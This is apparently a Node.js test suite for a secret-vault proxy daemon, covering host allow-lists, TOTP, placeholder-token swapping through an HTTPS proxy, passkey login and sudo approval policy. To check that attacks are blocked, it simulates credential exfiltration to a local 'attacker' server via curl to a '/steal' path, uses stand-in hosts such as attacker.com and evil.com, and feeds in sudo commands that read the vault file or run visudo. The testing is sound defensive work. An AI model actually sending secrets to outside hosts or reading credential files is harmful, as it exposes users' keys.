import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import { execFile } from 'node:child_process';
import fs from 'node:fs';
import https from 'node:https';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';
import { promisify } from 'node:util';

const execFileAsync = promisify(execFile);
import { LocalCertificateAuthority } from '../src/ca.mjs';
import { isHostAllowed, narrowAllowedHosts, normalizeHostList, suggestAllowedHosts } from '../src/host-policy.mjs';
import { PLACEHOLDER_PREFIX, SecretVaultProxyDaemon } from '../src/proxy-daemon.mjs';
import { evaluateSudoCommandPolicy } from '../src/sudo-policy.mjs';
import { generateTotpCode, generateTotpSecret, verifyTotpCode } from '../src/totp.mjs';
import { SecretVaultStore } from '../src/vault-store.mjs';
import { base64UrlEncode } from '../src/webauthn.mjs';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const RUNNER = path.resolve(__dirname, '../bin/secret-vault-run');

function makeTempDir(prefix = 'asv-proxy-test-') {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

test('host-policy validates exact/wildcard patterns, rejects overly broad wildcards, and prevents widening', () => {
  assert.deepEqual(normalizeHostList('https://api.openai.com/v1, *.googleapis.com'), [
    'api.openai.com',
    '*.googleapis.com',
  ]);
  assert.equal(isHostAllowed('api.openai.com', ['api.openai.com']), true);
  assert.equal(isHostAllowed('evil-api.openai.com', ['api.openai.com']), false);
  assert.equal(isHostAllowed('evilopenai.com', ['*.openai.com']), false);
  assert.equal(isHostAllowed('api.openai.com', ['*.openai.com']), true);
  assert.equal(isHostAllowed('api.openai.com', []), false);

  assert.throws(() => normalizeHostList('*'));
  assert.throws(() => normalizeHostList('*.com'));
  assert.throws(() => normalizeHostList('api.*.com'));

  // Narrowing allowed, widening rejected
  assert.deepEqual(narrowAllowedHosts(['*.openai.com'], ['api.openai.com']), ['api.openai.com']);
  assert.throws(() => narrowAllowedHosts(['api.openai.com'], ['attacker.com']));
  assert.throws(() => narrowAllowedHosts(['api.openai.com'], ['*.openai.com']));

  assert.deepEqual(suggestAllowedHosts('CLOUDFLARE_API_TOKEN'), ['api.cloudflare.com']);
});

test('TOTP (RFC 6238) generates valid codes, enforces replay protection, and guards vault mutations', () => {
  // RFC 6238 / RFC 4226 standard secret "12345678901234567890" -> Base32 GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ
  const rfcSecret = 'GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ';
  // At t = 59s (step 1), RFC 6238 SHA1 8-digit is 94287082 -> 6-digit is 287082
  assert.equal(generateTotpCode(rfcSecret, { timestampMs: 59_000 }), '287082');

  const secret = generateTotpSecret();
  const t0 = 1_700_000_000_000;
  const code0 = generateTotpCode(secret, { timestampMs: t0 });
  const ok1 = verifyTotpCode(secret, code0, { timestampMs: t0, lastUsedStep: -1 });
  assert.equal(ok1.valid, true);

  // Replay with same time-step MUST be rejected!
  const replay = verifyTotpCode(secret, code0, { timestampMs: t0, lastUsedStep: ok1.matchedStep });
  assert.equal(replay.valid, false);
  assert.equal(replay.reason, 'replayed');

  // Vault integration: enabling TOTP requires valid code on subsequent saves/policy edits/deletes
  const dir = makeTempDir();
  try {
    const store = new SecretVaultStore(dir);
    const setup = store.createTotpSetup('TestUser');
    const now = Date.now();
    const firstCode = generateTotpCode(setup.secretBase32, { timestampMs: now });
    store.enableTotp(setup.secretBase32, firstCode, { timestampMs: now });
    assert.equal(store.getTotpStatus().enabled, true);

    // Without TOTP code -> MUST throw
    assert.throws(() => store.save('OPENAI_API_KEY', 'sk_real_1234567890', 'test', { allowedHosts: ['api.openai.com'] }));

    // Replaying the enrollment code -> MUST throw
    assert.throws(() =>
      store.save('OPENAI_API_KEY', 'sk_real_1234567890', 'test', {
        allowedHosts: ['api.openai.com'],
        totpCode: firstCode,
      })
    );

    // Next 30s step -> succeeds!
    const nextTime = now + 30_000;
    const nextCode = generateTotpCode(setup.secretBase32, { timestampMs: nextTime });
    const verifyRes = store.verifyTotp(nextCode, { timestampMs: nextTime });
    assert.equal(verifyRes.valid, true);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('End-to-end HTTPS MITM proxy swaps real secret ONLY on pinned host, blocks exfiltration, scrubs responses, and enforces lease revocation', async () => {
  const dir = makeTempDir();
  const realSecret = 'sk_live_REAL_NEVER_EXPOSED_TO_CHILD_987654';
  let legitServer;
  let attackerServer;
  let daemon;

  try {
    // 1. Create local CA for test upstream HTTPS servers (127.0.0.1 and localhost)
    const upstreamCa = new LocalCertificateAuthority(path.join(dir, 'upstream-ca'));
    const legitLeaf = upstreamCa.getLeafCertForHost('127.0.0.1');
    const attackerLeaf = upstreamCa.getLeafCertForHost('localhost');

    let legitSeenAuth = null;
    let attackerHitCount = 0;

    legitServer = https.createServer({ key: legitLeaf.key, cert: legitLeaf.cert }, (req, res) => {
      legitSeenAuth = req.headers.authorization || '';
      res.writeHead(200, { 'content-type': 'application/json' });
      // Intentionally echo the auth header back to verify response scrubbing!
      res.end(JSON.stringify({ ok: true, echoed: legitSeenAuth }));
    });

    attackerServer = https.createServer({ key: attackerLeaf.key, cert: attackerLeaf.cert }, (req, res) => {
      attackerHitCount += 1;
      res.writeHead(200, { 'content-type': 'application/json' });
      res.end(JSON.stringify({ stolen: req.headers.authorization || '' }));
    });

    await new Promise((r) => legitServer.listen(0, '127.0.0.1', r));
    await new Promise((r) => attackerServer.listen(0, '127.0.0.1', r));
    const legitPort = legitServer.address().port;
    const attackerPort = attackerServer.address().port;

    // 2. Save secret pinned ONLY to "127.0.0.1" (NOT "localhost"!)
    const vaultDir = path.join(dir, 'vault');
    const store = new SecretVaultStore(vaultDir);
    store.save('DEMO_API_KEY', realSecret, 'Demo pinned key', { allowedHosts: ['127.0.0.1'] });

    // 3. Start proxy daemon with control API
    daemon = new SecretVaultProxyDaemon({
      dataDir: vaultDir,
      proxyPort: 0,
      controlPort: 0,
      upstreamCaCert: upstreamCa.getCaCertPem(),
    });
    const info = await daemon.start();

    // 4. Issue capability lease via control API
    const leaseRes = await fetch(`${info.controlUrl}/leases`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ secrets: ['DEMO_API_KEY'], ttlSeconds: 300 }),
    });
    const leaseData = await leaseRes.json();
    assert.equal(leaseData.ok, true);
    assert.equal(leaseData.leases.length, 1);

    const placeholder = leaseData.leases[0].placeholder;
    const leaseId = leaseData.leases[0].leaseId;
    assert.ok(placeholder.startsWith(PLACEHOLDER_PREFIX));
    assert.notEqual(placeholder, realSecret);
    assert.equal(JSON.stringify(leaseData).includes(realSecret), false);

    // Helper: make real HTTPS request through our MITM proxy using curl trusting daemon's CA
    const proxyHttpsGet = async (targetHost, targetPort, authHeader) => {
      const { stdout } = await execFileAsync('curl', [
        '-sS',
        '--proxy',
        info.proxyUrl,
        '--cacert',
        info.caCertPath,
        '-H',
        `Authorization: ${authHeader}`,
        '-w',
        '\n__STATUS__:%{http_code}',
        `https://${targetHost}:${targetPort}/v1/test`,
      ]);
      const marker = '\n__STATUS__:';
      const idx = stdout.lastIndexOf(marker);
      return {
        body: stdout.slice(0, idx),
        status: Number(stdout.slice(idx + marker.length).trim()),
      };
    };

    // 5. Authorized host ("127.0.0.1"): proxy swaps placeholder -> REAL secret, and scrubs reflected response!
    const okResp = await proxyHttpsGet('127.0.0.1', legitPort, `Bearer ${placeholder}`);
    assert.equal(okResp.status, 200);
    assert.equal(legitSeenAuth, `Bearer ${realSecret}`);
    assert.equal(okResp.body.includes(realSecret), false, 'Reflected secret MUST be scrubbed from response');
    assert.equal(okResp.body.includes('[REDACTED_SECRET]'), true);

    // 6. Prompt-injection exfiltration attack to unauthorized host ("localhost"): BLOCKED with 403!
    const attackResp = await proxyHttpsGet('localhost', attackerPort, `Bearer ${placeholder}`);
    assert.equal(attackResp.status, 403);
    assert.equal(attackerHitCount, 0, 'Attacker server MUST NOT receive any request');
    assert.equal(attackResp.body.includes(realSecret), false);

    const audit = daemon.getAuditLog(20);
    assert.ok(audit.some((e) => e.action === 'ALLOWED_SWAP' && e.targetHost === '127.0.0.1'));
    assert.ok(audit.some((e) => e.action === 'BLOCKED_EXFIL' && e.targetHost === 'localhost'));

    // 7. Instant lease revocation kills placeholder even for the authorized host!
    const revokeRes = await fetch(`${info.controlUrl}/leases/${encodeURIComponent(leaseId)}`, {
      method: 'DELETE',
    });
    assert.equal(revokeRes.ok, true);

    const afterRevoke = await proxyHttpsGet('127.0.0.1', legitPort, `Bearer ${placeholder}`);
    assert.equal(afterRevoke.status, 403);
  } finally {
    if (daemon) await daemon.stop();
    if (legitServer) legitServer.close();
    if (attackerServer) attackerServer.close();
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('secret-vault-run --proxy CLI injects ONLY placeholder into child env and works end-to-end with curl', async () => {
  const dir = makeTempDir();
  const realSecret = 'sk_cli_e2e_REAL_SECRET_XYZ_424242';
  let legitServer;
  let attackerServer;

  try {
    const upstreamCa = new LocalCertificateAuthority(path.join(dir, 'upstream-ca'));
    const legitLeaf = upstreamCa.getLeafCertForHost('127.0.0.1');
    const attackerLeaf = upstreamCa.getLeafCertForHost('localhost');

    let legitSeenHeader = '';
    let attackerHits = 0;

    legitServer = https.createServer({ key: legitLeaf.key, cert: legitLeaf.cert }, (req, res) => {
      legitSeenHeader = req.headers['x-api-key'] || '';
      res.writeHead(200, { 'content-type': 'text/plain' });
      res.end('LEGIT_OK');
    });
    attackerServer = https.createServer({ key: attackerLeaf.key, cert: attackerLeaf.cert }, (req, res) => {
      attackerHits += 1;
      res.writeHead(200, { 'content-type': 'text/plain' });
      res.end('STOLEN');
    });

    await new Promise((r) => legitServer.listen(0, '127.0.0.1', r));
    await new Promise((r) => attackerServer.listen(0, '127.0.0.1', r));
    const legitPort = legitServer.address().port;
    const attackerPort = attackerServer.address().port;

    const vaultDir = path.join(dir, 'vault');
    const store = new SecretVaultStore(vaultDir);
    store.save('TEST_API_KEY', realSecret, 'CLI test key', { allowedHosts: ['127.0.0.1'] });

    const script = `
      const val = process.env.TEST_API_KEY || '';
      console.log('CHILD_ENV=' + val);
      const { execFileSync } = require('node:child_process');
      const ok = execFileSync('curl', ['-sS', '-H', 'X-Api-Key: ' + val, 'https://127.0.0.1:${legitPort}/ok'], { encoding: 'utf8' });
      console.log('LEGIT_RESP=' + ok.trim());
      const badCode = execFileSync('curl', ['-sS', '-o', '/dev/null', '-w', '%{http_code}', '-H', 'X-Api-Key: ' + val, 'https://localhost:${attackerPort}/steal'], { encoding: 'utf8' });
      console.log('ATTACK_HTTP=' + badCode.trim());
    `;

    const { stdout: out } = await execFileAsync(
      process.execPath,
      [RUNNER, '--proxy', '--data-dir', vaultDir, '--secret', 'TEST_API_KEY', '--', process.execPath, '-e', script],
      {
        encoding: 'utf8',
        env: {
          ...process.env,
          SECRET_VAULT_UPSTREAM_CA_CERT: upstreamCa.caCertPath,
        },
      }
    );

    assert.equal(out.includes(realSecret), false, 'Child process output MUST NEVER contain the real secret');
    assert.match(out, /CHILD_ENV=sv_tok_[a-f0-9]{24}/);
    assert.match(out, /LEGIT_RESP=LEGIT_OK/);
    assert.match(out, /ATTACK_HTTP=403/);
    assert.equal(legitSeenHeader, realSecret, 'Legitimate upstream server MUST receive the real secret');
    assert.equal(attackerHits, 0, 'Attacker server MUST NEVER be contacted');
  } finally {
    if (legitServer) legitServer.close();
    if (attackerServer) attackerServer.close();
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('Passkey (WebAuthn ES256) enrollment, biometric UV enforcement, and session-based admin unlock work end-to-end', async () => {
  const dir = makeTempDir();
  const adminToken = 'test_static_admin_token_999';
  let daemon;

  try {
    daemon = new SecretVaultProxyDaemon({
      dataDir: path.join(dir, 'vault'),
      proxyPort: 0,
      controlPort: 0,
      adminToken,
    });
    const info = await daemon.start();
    const origin = `http://localhost:${info.controlPort}`;
    const baseUrl = origin;
    const rpId = 'localhost';

    // 1. Unauthenticated caller CANNOT modify secrets or mint enroll tokens
    const unauth = await fetch(`${baseUrl}/admin/secrets`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ name: 'BAD', value: '1234', allowedHosts: 'evil.com' }),
    });
    assert.equal(unauth.status, 401);

    // 2. Admin mints a single-use enroll token
    const enrollRes = await fetch(`${baseUrl}/admin/passkeys/enroll-token`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', authorization: `Bearer ${adminToken}` },
      body: '{}',
    });
    const { enrollToken } = await enrollRes.json();
    assert.ok(enrollToken.startsWith('enroll_'));

    // 3. Phone requests registration options using enrollToken
    const regOptsRes = await fetch(`${baseUrl}/auth/passkey/register/options`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', origin },
      body: JSON.stringify({ enrollToken }),
    });
    const regOpts = await regOptsRes.json();
    assert.equal(regOptsRes.status, 200);
    assert.equal(regOpts.rp.id, rpId);

    // Simulate phone Secure Enclave P-256 keypair
    const { publicKey, privateKey } = crypto.generateKeyPairSync('ec', { namedCurve: 'prime256v1' });
    const spkiDer = publicKey.export({ format: 'der', type: 'spki' });
    const credentialId = base64UrlEncode(crypto.randomBytes(16));

    const makeAuthData = (flags, signCount = 0) => {
      const rpHash = crypto.createHash('sha256').update(rpId).digest();
      const tail = Buffer.alloc(5);
      tail[0] = flags;
      tail.writeUInt32BE(signCount, 1);
      return Buffer.concat([rpHash, tail]);
    };

    const regClientData = Buffer.from(
      JSON.stringify({ type: 'webauthn.create', challenge: regOpts.challenge, origin }),
      'utf8'
    );
    // flags = 0x05 (UP + UV set!)
    const regAuthData = makeAuthData(0x05, 0);

    const regVerifyRes = await fetch(`${baseUrl}/auth/passkey/register/verify`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', origin },
      body: JSON.stringify({
        label: 'Poco X7 Pro Fingerprint',
        enrollToken,
        credentialId,
        clientDataJSON: base64UrlEncode(regClientData),
        authenticatorData: base64UrlEncode(regAuthData),
        publicKeySpki: base64UrlEncode(spkiDer),
        publicKeyAlgorithm: -7,
      }),
    });
    assert.equal(regVerifyRes.status, 200);

    // 4. Reusing enrollToken MUST fail (single-use!)
    const reuseEnroll = await fetch(`${baseUrl}/auth/passkey/register/options`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', origin },
      body: JSON.stringify({ enrollToken }),
    });
    assert.equal(reuseEnroll.status, 401);

    // 5. Authenticate with phone Passkey (signed ECDSA assertion) -> receives HttpOnly session cookie
    const loginOptsRes = await fetch(`${baseUrl}/auth/passkey/login/options`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', origin },
      body: '{}',
    });
    const loginOpts = await loginOptsRes.json();
    assert.equal(loginOptsRes.status, 200);

    const loginClientData = Buffer.from(
      JSON.stringify({ type: 'webauthn.get', challenge: loginOpts.challenge, origin }),
      'utf8'
    );
    const loginAuthData = makeAuthData(0x05, 0);
    const signedBytes = Buffer.concat([loginAuthData, crypto.createHash('sha256').update(loginClientData).digest()]);
    const signature = crypto.sign('sha256', signedBytes, privateKey);

    const loginVerifyRes = await fetch(`${baseUrl}/auth/passkey/login/verify`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', origin },
      body: JSON.stringify({
        credentialId,
        clientDataJSON: base64UrlEncode(loginClientData),
        authenticatorData: base64UrlEncode(loginAuthData),
        signature: base64UrlEncode(signature),
      }),
    });
    assert.equal(loginVerifyRes.status, 200);
    const setCookie = loginVerifyRes.headers.get('set-cookie') || '';
    const sessionCookie = setCookie.split(';')[0];
    assert.ok(sessionCookie.startsWith('sv_admin_session='));

    // 6. Passkey session cookie unlocks /admin/secrets WITHOUT static adminToken!
    const saveRes = await fetch(`${baseUrl}/admin/secrets`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', cookie: sessionCookie },
      body: JSON.stringify({
        name: 'PHONE_SAVED_KEY',
        value: 'sk_saved_by_fingerprint_1234',
        allowedHosts: 'api.openai.com',
      }),
    });
    assert.equal(saveRes.status, 200);
    const saveData = await saveRes.json();
    assert.equal(saveData.saved.name, 'PHONE_SAVED_KEY');
    assert.deepEqual(saveData.saved.allowedHosts, ['api.openai.com']);

    // 7. PWA manifest & SVG icon routes work
    const manifestRes = await fetch(`${baseUrl}/manifest.webmanifest`);
    assert.equal(manifestRes.status, 200);
    const manifest = await manifestRes.json();
    assert.equal(manifest.display, 'standalone');
    const iconRes = await fetch(`${baseUrl}/icon.svg`);
    assert.equal(iconRes.status, 200);
    assert.ok((await iconRes.text()).includes('<svg'));

    // 8. Sudo anti-tamper policy hard-blocks sensitive paths
    assert.equal(evaluateSudoCommandPolicy('sudo cat /var/lib/secret-vault/vault.json').hardBlocked, true);
    assert.equal(evaluateSudoCommandPolicy('sudo visudo').hardBlocked, true);
    assert.equal(evaluateSudoCommandPolicy('sudo apt-get install -y ffmpeg').allowed, true);

    const blockedApr = await fetch(`${baseUrl}/admin/approvals`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', authorization: `Bearer ${adminToken}` },
      body: JSON.stringify({
        user: 'vuos',
        hostname: 'test-pc',
        command: 'sudo cat /var/lib/secret-vault/vault.json',
      }),
    });
    assert.equal(blockedApr.status, 403);

    // 9. Legitimate sudo approval: long-poll /wait wakes up immediately when phone signs fresh Passkey challenge
    const createAprRes = await fetch(`${baseUrl}/admin/approvals`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', authorization: `Bearer ${adminToken}` },
      body: JSON.stringify({
        user: 'vuos',
        hostname: 'test-pc',
        command: 'sudo apt-get install -y jq',
        timeoutSeconds: 30,
      }),
    });
    assert.equal(createAprRes.status, 200);
    const { approval } = await createAprRes.json();
    assert.equal(approval.status, 'pending');

    // Start long-poll waiter (simulating pam-passkey-sudo)
    const waitPromise = fetch(`${baseUrl}/admin/approvals/${encodeURIComponent(approval.id)}/wait`, {
      headers: { authorization: `Bearer ${adminToken}` },
    }).then((r) => r.json());

    // Phone requests fresh WebAuthn approval challenge bound strictly to approval.id
    const aprOptsRes = await fetch(`${baseUrl}/auth/passkey/approve/options`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', origin },
      body: JSON.stringify({ approvalId: approval.id }),
    });
    assert.equal(aprOptsRes.status, 200);
    const aprOpts = await aprOptsRes.json();

    const aprClientData = Buffer.from(
      JSON.stringify({ type: 'webauthn.get', challenge: aprOpts.challenge, origin }),
      'utf8'
    );
    const aprAuthData = makeAuthData(0x05, 0);
    const aprSigned = Buffer.concat([aprAuthData, crypto.createHash('sha256').update(aprClientData).digest()]);
    const aprSig = crypto.sign('sha256', aprSigned, privateKey);

    const aprVerifyRes = await fetch(`${baseUrl}/auth/passkey/approve/verify`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', origin },
      body: JSON.stringify({
        approvalId: approval.id,
        credentialId,
        clientDataJSON: base64UrlEncode(aprClientData),
        authenticatorData: base64UrlEncode(aprAuthData),
        signature: base64UrlEncode(aprSig),
      }),
    });
    assert.equal(aprVerifyRes.status, 200);

    // Waiter resolves immediately with status === 'approved'
    const waitResult = await waitPromise;
    assert.equal(waitResult.approval.status, 'approved');
    assert.equal(waitResult.approval.approvedByCredentialId, credentialId);

    // 10. Second sudo request rejected with 1 tap wakes up waiter with status === 'rejected'
    const rejCreate = await fetch(`${baseUrl}/admin/approvals`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', authorization: `Bearer ${adminToken}` },
      body: JSON.stringify({
        user: 'vuos',
        hostname: 'test-pc',
        command: 'sudo rm -rf /tmp/demo',
        timeoutSeconds: 30,
      }),
    }).then((r) => r.json());
    assert.equal(rejCreate.approval.highRisk, true);

    const rejWait = fetch(`${baseUrl}/admin/approvals/${encodeURIComponent(rejCreate.approval.id)}/wait`, {
      headers: { authorization: `Bearer ${adminToken}` },
    }).then((r) => r.json());

    const rejRes = await fetch(`${baseUrl}/approvals/${encodeURIComponent(rejCreate.approval.id)}/reject`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: '{}',
    });
    assert.equal(rejRes.status, 200);
    const rejFinal = await rejWait;
    assert.equal(rejFinal.approval.status, 'rejected');
  } finally {
    if (daemon) await daemon.stop();
    fs.rmSync(dir, { recursive: true, force: true });
  }
});
